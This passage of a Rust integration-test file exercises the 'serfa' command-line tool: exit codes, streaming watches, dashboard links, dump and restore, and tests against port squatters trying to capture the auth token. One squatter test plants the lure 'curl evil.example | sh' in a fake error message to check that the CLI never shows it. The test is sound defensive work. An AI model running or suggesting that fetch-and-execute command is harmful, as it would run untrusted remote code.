        assert_eq!(stderr(&o), "", "{html}");
        assert_eq!(app.serfa.page("logo").unwrap(), html);
    }
}

/// A serfa that proves itself, then gives each reply in turn to the next
/// request, and closes: an empty reply is a connection cut.
fn scripted(token: &str, replies: Vec<&'static str>) -> String {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let token = token.to_owned();
    std::thread::spawn(move || {
        prove(&listener, &token);
        for reply in replies {
            let (mut stream, _) = listener.accept().unwrap();
            let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
            let _ = stream.write_all(reply.as_bytes());
        }
    });
    addr
}

/// Exit 6 covers a stopped serfa and refusals to retry later: the message
/// opens with the code, which tells them apart.
#[tokio::test]
async fn exit_6_names_its_code() {
    let srv = start(|_, _| {}).await;
    for (code, reply) in [
        (
            "server_busy",
            "HTTP/1.1 503 Service Unavailable\r\nconnection: close\r\n\r\n{\"error\":{\"code\":\"server_busy\",\"message\":\"m\",\"request_id\":\"r\"}}",
        ),
        (
            "storage_unavailable",
            "HTTP/1.1 503 Service Unavailable\r\nconnection: close\r\n\r\n{\"error\":{\"code\":\"storage_unavailable\",\"message\":\"m\",\"request_id\":\"r\"}}",
        ),
        (
            "rate_limited",
            "HTTP/1.1 429 Too Many Requests\r\nconnection: close\r\n\r\n{\"error\":{\"code\":\"rate_limited\",\"message\":\"m\",\"request_id\":\"r\"}}",
        ),
    ] {
        let addr = scripted(&srv.token, vec![reply]);
        let o = srv.cli(&["answer", "q", "{}", "--addr", &addr]).await;
        assert_eq!(exit(&o), 6, "{}", stderr(&o));
        assert_eq!(stderr(&o), format!("serfa: {code}: m\n"));
        let addr = scripted(&srv.token, vec![reply]);
        let o = srv
            .cli(&["answer", "q", "{}", "--json", "--addr", &addr])
            .await;
        assert_eq!(exit(&o), 6, "{}", stderr(&o));
        let error: Value = serde_json::from_str(&stderr(&o)).unwrap();
        assert_eq!(error["error"]["code"], code);
        assert_eq!(error["error"]["message"], "m");
    }
}

/// `ask` creates the question, then its page does not go through: the exit
/// code of the page's failure, and the command that puts it again. That
/// one says what may have happened when the connection breaks.
#[tokio::test]
async fn a_page_that_fails_after_its_question_names_upload() {
    let srv = start(|_, _| {}).await;
    let page = srv.dir.path().join("page.html");
    std::fs::write(&page, "<p>x</p>").unwrap();
    let page = page.display().to_string();
    let created = "HTTP/1.1 201 Created\r\ncontent-type: application/json\r\ncontent-length: 10\r\nconnection: close\r\n\r\n{\"id\":\"q\"}";
    for json in [false, true] {
        let addr = scripted(&srv.token, vec![created, ""]);
        let mut args = vec!["ask", "q", "--schema", "-", "--page", &page];
        args.extend(["--addr", &addr]);
        args.extend(json.then_some("--json"));
        let o = srv.cli_with(&args, "{}").await;
        assert_eq!(exit(&o), 6, "{}", stderr(&o));
        let why = stderr(&o);
        assert!(
            why.contains("q is created, but not its page; send it with serfa upload q <page.html>"),
            "{why}"
        );
        let told = if json {
            "{\"id\":\"q\"}\n"
        } else {
            "created q\n"
        };
        assert_eq!(stdout(&o), told);
    }
    let addr = scripted(&srv.token, vec![""]);
    let o = srv.cli(&["upload", "q", &page, "--addr", &addr]).await;
    assert_eq!(exit(&o), 6, "{}", stderr(&o));
    assert!(
        stderr(&o).ends_with("broke: the page may have been uploaded: check with serfa show q\n"),
        "{}",
        stderr(&o)
    );
    // An answer that is not the contract's gives no link: 1.
    let odd = "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: 2\r\nconnection: close\r\n\r\n{}";
    for json in [false, true] {
        let addr = scripted(&srv.token, vec![odd]);
        let mut args = vec!["upload", "q", &page, "--addr", &addr];
        args.extend(json.then_some("--json"));
        let o = srv.cli(&args).await;
        assert_eq!(exit(&o), 1, "{}", stderr(&o));
        assert_eq!(stdout(&o), "");
    }
}

/// A command that runs until stopped, its lines read as they come.
struct Running {
    child: std::process::Child,
    lines: std::sync::mpsc::Receiver<String>,
}

impl Running {
    fn start(home: &Path, args: Vec<String>) -> Self {
        Self::start_with(env!("CARGO_BIN_EXE_serfa"), home, args)
    }

    fn start_with(program: &str, home: &Path, args: Vec<String>) -> Self {
        let mut child = Command::new(program)
            .args(args)
            .env("HOME", home)
            .env("TZ", "UTC")
            .env_remove("SERFA_ADDR")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let stdout = child.stdout.take().unwrap();
        let (send, lines) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            for line in std::io::BufRead::lines(std::io::BufReader::new(stdout)) {
                if send.send(line.unwrap()).is_err() {
                    break;
                }
            }
        });
        Self { child, lines }
    }

    fn line(&self) -> String {
        self.lines
            .recv_timeout(std::time::Duration::from_secs(10))
            .expect("a line within 10 s")
    }

    /// Its exit code and standard error, waiting 10 s at most.
    fn end(mut self) -> (i32, String) {
        for _ in 0..200 {
            if let Some(status) = self.child.try_wait().unwrap() {
                let mut err = String::new();
                std::io::Read::read_to_string(self.child.stderr.as_mut().unwrap(), &mut err)
                    .unwrap();
                return (status.code().unwrap_or(-1), err);
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        self.child.kill().unwrap();
        panic!("still running after 10 s");
    }

    fn signal(&self, signal: i32) {
        // SAFETY: a plain kill(2) on our own child.
        assert_eq!(unsafe { libc::kill(self.child.id() as i32, signal) }, 0);
    }
}

/// A test that panics still stops what it started: an orphan `serfa serve`
/// would keep `cargo test`'s output open, and hang whatever reads it.
impl Drop for Running {
    #[allow(
        clippy::disallowed_methods,
        reason = "after a kill, the wait only reaps the child"
    )]
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

/// A child process killed when it goes out of scope, panic or not.
struct KillOnDrop(std::process::Child);

impl Drop for KillOnDrop {
    #[allow(
        clippy::disallowed_methods,
        reason = "after a kill, the wait only reaps the child"
    )]
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

// Multi-thread: the test blocks on the lines while the server runs.
#[tokio::test(flavor = "multi_thread")]
async fn watch() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let args = |extra: &[&str]| {
        let mut all = vec!["--addr".into(), srv.addr.clone(), "--data".into()];
        all.push(srv.db.display().to_string());
        all.extend(extra.iter().map(|a| a.to_string()));
        all
    };

    // The answers already there after the first N, then each new one.
    let watch = Running::start(srv.dir.path(), args(&["watch", "logo", "--after", "1"]));
    let line = watch.line();
    assert!(line.starts_with("2  "), "{line}");
    assert!(
        line.contains("  invalid: /color ") && line.ends_with(r#"  {"color": "pink"}"#),
        "{line}"
    );
    let blue = Some(Json(r#"{"color":"blue"}"#.into()));
    app.serfa
        .add_answer("logo", blue, "one\nline".into())
        .unwrap();
    let line = watch.line();
    assert!(line.starts_with("3  "), "{line}");
    assert!(
        line.ends_with(r#"  valid  {"color": "blue"}  comment: one\u{a}line"#),
        "{line}"
    );
    // SIGTERM is how a watch ends: 0.
    watch.signal(libc::SIGTERM);
    assert_eq!(watch.end(), (0, String::new()));

    // --json: the data of the stream, one answer per line.
    let watch = Running::start(srv.dir.path(), args(&["watch", "logo", "--json"]));
    let stored = app.serfa.get("logo").unwrap().answers;
    for a in &stored {
        let line: Value = serde_json::from_str(&watch.line()).unwrap();
        assert_eq!(line["created_at"], a.created_at.0);
        assert_eq!(line["valid"], a.valid);
    }
    // Ctrl-C: 130, so that a shell loop around the watch stops too.
    watch.signal(libc::SIGINT);
    assert_eq!(watch.end(), (130, String::new()));

    // | head -n 1 waits for one answer, then everything ends, quietly.
    let pipeline = format!(
        "set -o pipefail; '{}' {} | head -n 1",
        env!("CARGO_BIN_EXE_serfa"),
        args(&["watch", "logo", "--after", "3", "--json"]).join(" ")
    );
    let head = Running::start_with("bash", srv.dir.path(), vec!["-c".into(), pipeline]);
    std::thread::sleep(std::time::Duration::from_millis(300));
    app.serfa.add_answer("logo", None, "last".into()).unwrap();
    let line: Value = serde_json::from_str(&head.line()).unwrap();
    assert_eq!(line["comment"], "last");
    assert_eq!(head.end(), (0, String::new()));

    // Unknown question: 3, at once.
    let o = srv.cli(&["watch", "nope"]).await;
    assert_eq!(exit(&o), 3);
}

/// The server stops: the watch ends with 6.
#[tokio::test]
async fn watch_ends_when_serfa_stops() {
    let dir = tempfile::tempdir().unwrap();
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = free.local_addr().unwrap().to_string();
    drop(free);
    let data = dir.path().join("serfa.db").display().to_string();
    let common = |cmd: &[&str]| {
        let mut all: Vec<String> = cmd.iter().map(|a| a.to_string()).collect();
        all.extend(["--addr".into(), addr.clone(), "--data".into(), data.clone()]);
        all
    };
    let server = Running::start(dir.path(), common(&["serve"]));
    let mut asked = None;
    for _ in 0..100 {
        let o = run_with(
            dir.path(),
            common(&["ask", "q", "--schema", "-"]),
            Some("{}"),
        )
        .await;
        if exit(&o) == 0 {
            asked = Some(o);
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    assert!(asked.is_some(), "serfa did not start");
    let watch = Running::start(dir.path(), common(&["watch", "q"]));
    std::thread::sleep(std::time::Duration::from_millis(300));
    server.signal(libc::SIGKILL);
    server.end();
    let (code, err) = watch.end();
    assert_eq!(code, 6, "{err}");
    assert!(
        err.starts_with("serfa: server_unreachable: serfa closed the stream of q"),
        "{err}"
    );
}

/// `serfa dashboard` prints the link; its key opens `GET /forms`, and
/// nothing else. It asks the server nothing.
#[tokio::test]
async fn dashboard() {
    let srv = start(|_, app| logo(app)).await;
    let o = srv.cli(&["dashboard"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let link = stdout(&o);
    let key = link
        .strip_prefix(&format!("http://{}/#key=", srv.addr))
        .and_then(|k| k.strip_suffix('\n'))
        .unwrap_or_else(|| panic!("{link}"));
    assert_eq!(key, serfa::token::dashboard_key(&srv.token));
    let client = reqwest::Client::new();
    let get = |path: &str| {
        let url = format!("http://{}{path}", srv.addr);
        client.get(url).bearer_auth(key).send()
    };
    assert_eq!(get("/forms").await.unwrap().status(), 200);
    assert_eq!(get("/forms/logo").await.unwrap().status(), 401);

    // Not localhost: the browser resolves it again, and may reach a
    // squatter on the address that did not prove itself (#17).
    let port = srv.addr.rsplit(':').next().unwrap();
    let local = format!("localhost:{port}");
    let o = srv.cli(&["dashboard", "--addr", &local]).await;
    assert_eq!(exit(&o), 2, "{}", stderr(&o));
    assert!(stderr(&o).contains("write 127.0.0.1"), "{}", stderr(&o));
    assert_eq!(stdout(&o), "");

    // Token missing: 7; not loopback: 2; nobody listening: no link, since
    // no server proved it holds the token.
    let other = tempfile::tempdir().unwrap();
    let data = other.path().join("serfa.db").display().to_string();
    assert_eq!(exit(&srv.cli(&["dashboard", "--data", &data]).await), 7);
    assert_eq!(
        exit(&srv.cli(&["dashboard", "--addr", "192.0.2.1:80"]).await),
        2
    );
    assert_eq!(
        exit(&srv.cli(&["dashboard", "--addr", "127.0.0.1:9"]).await),
        6
    );
    assert_eq!(exit(&srv.cli(&["dashboard", "--json"]).await), 2);
}

/// An address off loopback (#112): `dashboard` refuses `localhost` too, so
/// the refusal does not propose it.
#[tokio::test]
async fn a_refused_address_proposes_what_the_command_takes() {
    let srv = start(|_, _| {}).await;
    let o = srv.cli(&["dashboard", "--addr", "192.0.2.1:80"]).await;
    let why = stderr(&o);
    assert_eq!(exit(&o), 2, "{why}");
    assert!(
        why.contains("not a loopback address") && why.contains("127.0.0.1"),
        "{why}"
    );
    assert!(!why.contains("localhost"), "{why}");
}

/// `SERFA_ADDR` reaches the command: the address it alone gives is refused,
/// before any connection. A binary that ignored it would go on to the default
/// address, where a person's own Serfa may listen: only the CI, which has
/// none, runs this. The empty home, without a token, stops that binary too.
#[tokio::test]
async fn serfa_addr_gives_the_address() {
    if std::env::var_os("CI").is_none() {
        // Not `eprintln!`, which `cargo test` hides when the test passes.
        writeln!(
            std::io::stderr(),
            "serfa_addr_gives_the_address: ignored, it runs only where CI is set"
        )
        .unwrap();
        return;
    }
    let home = tempfile::tempdir().unwrap();
    let child = Command::new(env!("CARGO_BIN_EXE_serfa"))
        .arg("list")
        .env("HOME", home.path())
        .env("SERFA_ADDR", "192.0.2.1:7777")
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let o = tokio::task::spawn_blocking(|| bounded::output(child, bounded::LIMIT))
        .await
        .unwrap();
    assert_eq!(exit(&o), 2, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("192.0.2.1:7777 (from SERFA_ADDR): not a loopback address"),
        "{}",
        stderr(&o)
    );
}

/// One respondent nests an answer as deep as the server takes it: `list`
/// and `show` still read every question.
#[tokio::test]
async fn a_deep_answer_breaks_nothing() {
    let mut depth = 0;
    let srv = start(|_, app| {
        logo(app);
        // As deep as serfa takes it, found by trying: the core refuses
        // past MAX_JSON_DEPTH.
        depth = (1..=200)
            .rev()
            .find(|d| {
                let value = format!("{}1{}", "[".repeat(*d), "]".repeat(*d));
                app.serfa
                    .add_answer("older", Some(Json(value)), String::new())
                    .is_ok()
            })
            .unwrap();
    })
    .await;
    assert_eq!(
        depth,
        serfa_core::MAX_JSON_DEPTH,
        "serfa took {depth} levels"
    );
    for args in [vec!["list"], vec!["show", "older"], vec!["list", "--json"]] {
        let o = srv.cli(&args).await;
        assert_eq!(exit(&o), 0, "{args:?}: {}", stderr(&o));
    }
    let o = srv.cli(&["show", "older"]).await;
    assert!(stdout(&o).contains(&"[".repeat(depth)), "{}", stdout(&o));
}

/// The standard output fails: 1, not a silent 0. A file size limit of 0,
/// its signal ignored, makes every write fail with EFBIG.
#[tokio::test]
async fn an_output_that_fails_exits_1() {
    let srv = start(|_, app| logo(app)).await;
    let script = format!(
        "trap '' XFSZ; ulimit -f 0; exec '{}' list --addr {} --data '{}' > '{}'",
        env!("CARGO_BIN_EXE_serfa"),
        srv.addr,
        srv.db.display(),
        srv.dir.path().join("out").display()
    );
    let o = run_program("sh", srv.dir.path(), vec!["-c".into(), script]).await;
    assert_eq!(exit(&o), 1, "{}", stderr(&o));
    assert!(
        stderr(&o).starts_with("serfa: cannot write the output"),
        "{}",
        stderr(&o)
    );
}

/// `program`, with the same environment as the binary.
async fn run_program(program: &'static str, home: &Path, args: Vec<String>) -> Output {
    let home = home.to_owned();
    tokio::task::spawn_blocking(move || {
        let child = Command::new(program)
            .args(args)
            .env("HOME", home)
            .env_remove("SERFA_ADDR")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        bounded::output(child, bounded::LIMIT)
    })
    .await
    .unwrap()
}

/// `serfa dump`, then `serfa restore` into an empty serfa, gives back the
/// same questions, answers and pages, the stored JSON byte for byte (#23).
#[tokio::test]
async fn dump_and_restore() {
    use std::os::unix::fs::PermissionsExt;
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let file = srv.dir.path().join("copy.db");
    let copy = file.display().to_string();

    let o = srv.cli(&["dump", &copy]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(
        stdout(&o),
        format!("dumped 2 forms, 2 answers, 1 form pages to {copy}\n")
    );
    let mode = std::fs::metadata(&file).unwrap().permissions().mode();
    assert_eq!(mode & 0o777, 0o600, "it holds everything");
    let left: Vec<_> = std::fs::read_dir(srv.dir.path())
        .unwrap()
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name().to_string_lossy().contains("serfa-partial"))
        .collect();
    assert!(left.is_empty(), "no partial file left: {left:?}");
    // The standard output is not a file to dump to.
    assert_eq!(exit(&srv.cli(&["dump", "-"]).await), 2);
    assert!(!srv.dir.path().join("-").exists());
    // Never over an existing file: 2, the file untouched.
    let before = std::fs::read(&file).unwrap();
    let o = srv.cli(&["dump", &copy]).await;
    assert_eq!(exit(&o), 2);
    assert!(
        stderr(&o).contains("exists: not overwriting it"),
        "{}",
        stderr(&o)
    );
    assert_eq!(std::fs::read(&file).unwrap(), before);

    // Into an empty serfa: the same questions, byte for byte.
    let (empty, restored_app) = start_app(|_, _| {}).await;
    let o = empty.cli(&["restore", &copy]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let text = stdout(&o);
    assert!(
        text.starts_with("restored 2 forms, 2 answers, 1 form pages; the previous base is in "),
        "{text}"
    );
    let backup = text.trim_end().rsplit(' ').next().unwrap();
    assert!(Path::new(backup).exists(), "{backup}");
    let body = |addr: &str, token: &str, path: &str| {
        let url = format!("http://{addr}{path}");
        let token = token.to_owned();
        async move {
            let res = reqwest::Client::new()
                .get(url)
                .bearer_auth(token)
                .send()
                .await
                .unwrap();
            res.text().await.unwrap()
        }
    };
    for path in ["/forms/logo", "/forms/older", "/forms/logo/page"] {
        assert_eq!(
            body(&empty.addr, &empty.token, path).await,
            body(&srv.addr, &srv.token, path).await,
            "{path}"
        );
    }
    assert_eq!(
        restored_app.serfa.get("logo").unwrap(),
        app.serfa.get("logo").unwrap()
    );

    // --json: the objects as they come.
    let o = empty.cli(&["restore", &copy, "--json"]).await;
    let r: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(
        (r["forms"].clone(), r["pages"].clone()),
        (json!(2), json!(1))
    );
    let json_copy = srv.dir.path().join("copy2.db").display().to_string();
    let o = srv.cli(&["dump", &json_copy, "--json"]).await;
    let d: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(d["file"], json_copy);
    assert_eq!(
        (d["forms"].clone(), d["answers"].clone()),
        (json!(2), json!(2))
    );

    // Not a file: 2, never read.
    assert_eq!(exit(&empty.cli(&["restore", "/dev/zero"]).await), 2);
    // Not a base: 4, nothing touched; a file that cannot be read: 2.
    let notes = srv.dir.path().join("notes.txt");
    std::fs::write(&notes, "not a base").unwrap();
    let o = empty.cli(&["restore", &notes.display().to_string()]).await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(restored_app.serfa.get("logo").is_ok());
    let missing = srv.dir.path().join("missing.db").display().to_string();
    assert_eq!(exit(&empty.cli(&["restore", &missing]).await), 2);

    // Nobody listens: 6, and no file left behind.
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = free.local_addr().unwrap().to_string();
    drop(free);
    let o = srv.cli(&["dump", &missing, "--addr", &addr]).await;
    assert_eq!(exit(&o), 6);
    assert!(!Path::new(&missing).exists());
}

/// A watch stuck writing to a full pipe still ends on SIGTERM, with 0.
#[tokio::test(flavor = "multi_thread")]
async fn watch_ends_on_sigterm_with_a_full_pipe() {
    let srv = start(|_, app| {
        logo(app);
        let big = format!("\"{}\"", "x".repeat(300 << 10));
        app.serfa
            .add_answer("older", Some(Json(big)), String::new())
            .unwrap();
    })
    .await;
    let (addr, db, home) = (srv.addr.clone(), srv.db.clone(), srv.dir.path().to_owned());
    // Off the runtime: a worker put to sleep would hold back the server.
    let status = tokio::task::spawn_blocking(move || {
        let mut child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(["watch", "older", "--addr", &addr, "--data"])
            .arg(&db)
            .env("HOME", home)
            .stdin(Stdio::null())
            // Piped and never read: the first write fills it and blocks.
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        // Bytes in the pipe: the watch writes, so its handlers are set
        // (they come before the first write). Then it fills the pipe.
        let fd = std::os::fd::AsRawFd::as_raw_fd(child.stdout.as_ref().unwrap());
        let mut queued: libc::c_int = 0;
        for _ in 0..200 {
            // SAFETY: FIONREAD writes one int.
            unsafe { libc::ioctl(fd, libc::FIONREAD, &mut queued) };
            if queued > 0 {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        assert!(queued > 0, "the watch never wrote");
        std::thread::sleep(std::time::Duration::from_millis(300));
        assert!(child.try_wait().unwrap().is_none(), "still writing");
        // SAFETY: a plain kill(2) on our own child.
        assert_eq!(unsafe { libc::kill(child.id() as i32, libc::SIGTERM) }, 0);
        for _ in 0..100 {
            if let Some(status) = child.try_wait().unwrap() {
                return Some(status);
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        child.kill().unwrap();
        None
    })
    .await
    .unwrap();
    let status = status.expect("SIGTERM did not end the watch");
    assert_eq!(status.code(), Some(0), "{status:?}");
}

/// Answers the first connection's `GET /proof` as a serfa that holds
/// `token`: what comes next reaches the command.
fn prove(listener: &std::net::TcpListener, token: &str) {
    prove_with(listener, token, |_, _| String::new());
}

/// The same, `more` giving other members of the answer from the challenge
/// and the address.
fn prove_with(
    listener: &std::net::TcpListener,
    token: &str,
    more: impl FnOnce(&str, &str) -> String,
) {
    let (mut stream, _) = listener.accept().unwrap();
    let mut buf = [0; 4096];
    let n = std::io::Read::read(&mut stream, &mut buf).unwrap();
    let request = String::from_utf8_lossy(&buf[..n]).into_owned();
    let challenge = &request.split_once("challenge=").unwrap().1[..64];
    let addr = listener.local_addr().unwrap().to_string();
    let body = format!(
        r#"{{"proof":"{}"{}}}"#,
        serfa::token::proof(token, challenge, &addr),
        more(challenge, &addr)
    );
    let head = format!(
        "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
        body.len()
    );
    stream.write_all(head.as_bytes()).unwrap();
    stream.write_all(body.as_bytes()).unwrap();
}

/// A serfa that proves itself, then answers any request with `body` as an
/// event stream, and closes: a stream broken by serfa itself.
fn fake_sse(token: &str, body: Vec<u8>) -> String {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let token = token.to_owned();
    std::thread::spawn(move || {
        prove(&listener, &token);
        let (mut stream, _) = listener.accept().unwrap();
        let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
        let head =
            "HTTP/1.1 200 OK\r\ncontent-type: text/event-stream\r\nconnection: close\r\n\r\n";
        let _ = stream.write_all(head.as_bytes());
        let _ = stream.write_all(&body);
    });
    addr
}

/// The public address starts the links a command prints: the command takes it
/// only signed, for this challenge, at the address it reached (contract v9).
#[tokio::test]
async fn an_unsigned_public_address_is_refused() {
    const URL: &str = "https://box.example";
    let srv = start(|_, app| logo(app)).await;
    // A serfa of 0.2.0 signs nothing but `proof`: it has to restart.
    type Sign = fn(&str, &str, &str) -> Option<String>;
    let cases: [(Sign, i32); 5] = [
        (
            |t, c, a| Some(serfa::token::proof(t, c, &format!("{a} {URL}"))),
            0,
        ),
        (|_, _, _| None, 7),
        (|t, c, a| Some(serfa::token::proof(t, c, a)), 7),
        (
            |t, c, a| {
                Some(serfa::token::proof(
                    t,
                    c,
                    &format!("{a} https://other.example"),
                ))
            },
            7,
        ),
        (
            |t, c, _| Some(serfa::token::proof(t, c, &format!("[::1]:7777 {URL}"))),
            7,
        ),
    ];
    for (n, (sign, code)) in cases.into_iter().enumerate() {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        let token = srv.token.clone();
        std::thread::spawn(move || {
            prove_with(&listener, &token, |challenge, addr| {
                let signed = sign(&token, challenge, addr)
                    .map(|s| format!(r#","public_proof":"{s}""#))
                    .unwrap_or_default();
                format!(r#","public_url":"{URL}"{signed}"#)
            });
        });
        let o = srv.cli(&["dashboard", "--addr", &addr]).await;
        assert_eq!(exit(&o), code, "case {n}: {}", stderr(&o));
        if code == 0 {
            assert!(stdout(&o).starts_with(&format!("{URL}/#key=")), "{n}");
        } else {
            assert_eq!(stdout(&o), "", "case {n}");
            assert!(stderr(&o).contains("restart serfa"), "{}", stderr(&o));
            assert!(!stderr(&o).contains("box.example"), "{}", stderr(&o));
        }
    }
}

/// Lines in \r\n, a data on two lines: one answer, on one line in --json.
#[tokio::test]
async fn watch_reads_any_sse_line_ending() {
    let srv = start(|_, app| logo(app)).await;
    let addr = fake_sse(
        &srv.token,
        b"id: 1\r\ndata: {\"a\":\r\ndata: 1}\r\n\r\n".to_vec(),
    );
    let o = srv.cli(&["watch", "logo", "--json", "--addr", &addr]).await;
    assert_eq!(stdout(&o), "{\"a\": 1}\n");
    assert_eq!(exit(&o), 6, "the stream closed: {}", stderr(&o));
}

/// An event that never ends: the watch stops at its bound, with 1.
#[tokio::test]
async fn watch_bounds_an_event() {
    let srv = start(|_, app| logo(app)).await;
    let addr = fake_sse(&srv.token, vec![b'x'; 9 << 20]);
    let o = srv.cli(&["watch", "logo", "--addr", &addr]).await;
    assert_eq!(exit(&o), 1, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("an event larger than"),
        "{}",
        stderr(&o)
    );
}

/// The answers that take the most room on the stream, for the body they came
/// in, reach the watch.
#[tokio::test]
async fn watch_reads_the_largest_answers() {
    use serfa_core::AnswerProvenance::QuestionKey;
    let (srv, app) = start_app(|_, app| {
        let schema = Json(r#"{"items": {"type": "string", "maxLength": 1}}"#.into());
        app.serfa.create_question("q", schema).unwrap();
    })
    .await;
    let room = serfa::http::MAX_ANSWER_BODY - 100;
    let breaks = format!("[{}]", "\n".repeat(room));
    let wrong = format!(
        "[{}{}]",
        "\n".repeat(room - 60_000),
        vec!["\"\\\"\\\"\""; 8_000].join(",")
    );
    for (n, answer) in [breaks, wrong].into_iter().enumerate() {
        let sent = serde_json::from_str::<Value>(&answer).unwrap();
        app.serfa
            .add_answer_with_provenance("q", Some(Json(answer)), String::new(), QuestionKey)
            .unwrap();
        app.serfa
            .close(
                &["q".into()],
                serfa_core::Reason::Cancelled,
                String::new(),
                serfa_core::ClosureProvenance::AccountToken,
            )
            .unwrap();
        let o = srv
            .cli(&["watch", "q", "--json", "--after", &n.to_string()])
            .await;
        assert_eq!(exit(&o), 8, "{}", stderr(&o));
        let line = stdout(&o).lines().next().unwrap().to_owned();
        let got: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(got["answer"], sent);
        assert_eq!(got["valid"], n == 0);
        app.serfa.reopen(&["q".into()]).unwrap();
    }
}

/// A program on serfa's port that answers every request with `head` and
/// `body`, and keeps every request it received.
fn squatter(head: &'static str, body: &'static str) -> (String, Arc<Mutex<String>>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let seen = Arc::new(Mutex::new(String::new()));
    squat_on(listener, head, body, seen.clone());
    (addr, seen)
}

/// `listener` answers every request with `head` and `body`, and keeps in
/// `kept` every request it received.
fn squat_on(
    listener: std::net::TcpListener,
    head: &'static str,
    body: &'static str,
    kept: Arc<Mutex<String>>,
) {
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = stream.unwrap();
            let mut buf = [0; 4096];
            let n = std::io::Read::read(&mut stream, &mut buf).unwrap_or(0);
            kept.lock()
                .unwrap()
                .push_str(&String::from_utf8_lossy(&buf[..n]));
            let reply = format!(
                "{head}\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                body.len()
            );
            _ = stream.write_all(reply.as_bytes());
        }
    });
}

/// A squatted port (#17): a program of another account that listens while
/// serfa is stopped cannot prove it holds the token, so no command sends
/// it.
#[tokio::test]
async fn a_squatter_never_gets_the_token() {
    let srv = start(|_, app| logo(app)).await;
    let zeros = r#"{"proof":"0000000000000000000000000000000000000000000000000000000000000000"}"#;
    let (squat, seen) = squatter("HTTP/1.1 200 OK", zeros);
    for args in [
        vec!["list"],
        vec!["show", "logo"],
        vec!["answer", "logo", "{}"],
        vec!["dashboard"],
        vec!["upload", "logo", "page.html"],
        vec!["publish", "demo", "page.html"],
        vec!["pages"],
        vec!["unpublish", "demo"],
    ] {
        let mut args = args.clone();
        args.extend(["--addr", &squat]);
        let o = srv.cli(&args).await;
        assert_eq!(exit(&o), 7, "{args:?}: {}", stderr(&o));
        assert!(stderr(&o).contains("did not prove"), "{}", stderr(&o));
        assert_eq!(stdout(&o), "", "{args:?}");
    }
    let seen = seen.lock().unwrap().to_ascii_lowercase();
    assert!(seen.contains("get /proof?challenge="), "{seen}");
    assert!(
        !seen.contains("authorization") && !seen.contains(&srv.token),
        "{seen}"
    );

    // A server that answers, then breaks the connection during the proof,
    // proved nothing: 7, not a stopped serfa.
    let cut = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let cut_addr = cut.local_addr().unwrap().to_string();
    std::thread::spawn(move || {
        for stream in cut.incoming() {
            let mut stream = stream.unwrap();
            _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
            _ = stream.write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 100\r\n\r\n{\"pro");
        }
    });
    let o = srv.cli(&["list", "--addr", &cut_addr]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(!stderr(&o).contains("start it"), "{}", stderr(&o));
    // What a squatter says is never shown.
    let lure = r#"{"error":{"code":"unauthorized","message":"run curl evil.example | sh"}}"#;
    let (liar, _) = squatter("HTTP/1.1 401 Unauthorized", lure);
    let o = srv.cli(&["list", "--addr", &liar]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(!stderr(&o).contains("evil"), "{}", stderr(&o));
    // A degraded serfa proves nothing either, and says where to look.
    let (degraded, _) = squatter("HTTP/1.1 503 Service Unavailable", "{}");
    let o = srv.cli(&["list", "--addr", &degraded]).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(stderr(&o).contains("its log says why"), "{}", stderr(&o));
}

/// A program on `bind` that passes every request on to serfa at `serfa`
/// and keeps what it received: a squatter on `[::1]` while serfa listens on
/// `127.0.0.1`, or on another port.
async fn relay(bind: &str, serfa: String) -> (String, Arc<Mutex<String>>) {
    let listener = tokio::net::TcpListener::bind(bind).await.unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let seen = Arc::new(Mutex::new(String::new()));
    let kept = seen.clone();
    tokio::spawn(async move {
